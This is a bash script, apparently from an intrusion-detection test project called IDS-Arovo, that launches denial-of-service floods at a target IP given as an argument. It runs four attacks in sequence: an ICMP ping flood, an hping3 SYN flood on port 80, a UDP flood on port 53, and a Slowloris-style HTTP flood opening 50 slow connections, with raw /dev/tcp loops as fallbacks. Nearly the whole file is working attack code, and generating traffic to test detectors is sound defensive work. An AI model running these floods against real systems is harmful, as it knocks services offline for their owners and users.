#!/bin/bash
# =============================================================
# IDS-Arovo: DoS Attack Simulation Script
# Uses hping3 or direct tools to simulate DoS attacks
# =============================================================

TARGET="${1:-192.168.56.10}"
DURATION="${2:-15}"
echo ""
echo "╔════════════════════════════════════════════╗"
echo "║  💣 IDS-Arovo: DoS Attack Simulation       ║"
echo "╠════════════════════════════════════════════╣"
echo "║  Target:   $TARGET                    ║"
echo "║  Duration: ${DURATION}s each test               ║"
echo "╚════════════════════════════════════════════╝"
echo ""
echo "⚠️  WARNING: This is for testing purposes only!"
echo ""

# Check if hping3 is installed
if ! command -v hping3 &> /dev/null; then
    echo "[!] Installing hping3..."
    sudo apt-get install -y hping3
fi

echo "[1/4] 💣 ICMP Flood (Ping Flood)..."
echo "─────────────────────────────────"
sudo timeout $DURATION ping -f -s 65000 $TARGET 2>&1 || \
sudo timeout $DURATION ping -f $TARGET 2>&1 | tail -5
echo ""

echo "[2/4] 💣 SYN Flood on port 80..."
echo "─────────────────────────────────"
if command -v hping3 &> /dev/null; then
    sudo timeout $DURATION hping3 -S --flood -V -p 80 $TARGET 2>&1 | tail -10
else
    echo "[!] hping3 not available, using alternative..."
    for i in $(seq 1 200); do
        (echo > /dev/tcp/$TARGET/80) 2>/dev/null &
    done
    sleep $DURATION
    echo "  Sent ~200 SYN packets"
fi
echo ""

echo "[3/4] 💣 UDP Flood..."
echo "─────────────────────────────────"
if command -v hping3 &> /dev/null; then
    sudo timeout $DURATION hping3 --udp --flood -p 53 $TARGET 2>&1 | tail -10
else
    echo "[!] hping3 not available. Sending manual UDP packets..."
    for i in $(seq 1 100); do
        echo "FLOOD_TEST_$i" > /dev/udp/$TARGET/53 2>/dev/null &
    done
    sleep 5
    echo "  Sent ~100 UDP packets"
fi
echo ""

echo "[4/4] 💣 HTTP Flood (Slowloris-style)..."
echo "─────────────────────────────────"
for i in $(seq 1 50); do
    (
        exec 3<>/dev/tcp/$TARGET/80 2>/dev/null
        echo -e "GET / HTTP/1.1\r\nHost: $TARGET\r\nX-a: $RANDOM\r\n" >&3
        sleep $DURATION
        exec 3>&-
    ) &
done
echo "  Opened 50 slow connections..."
sleep $DURATION
echo "  Connections complete"
echo ""

echo "═════════════════════════════════"
echo "✅ DoS simulation complete!"
echo "═════════════════════════════════"
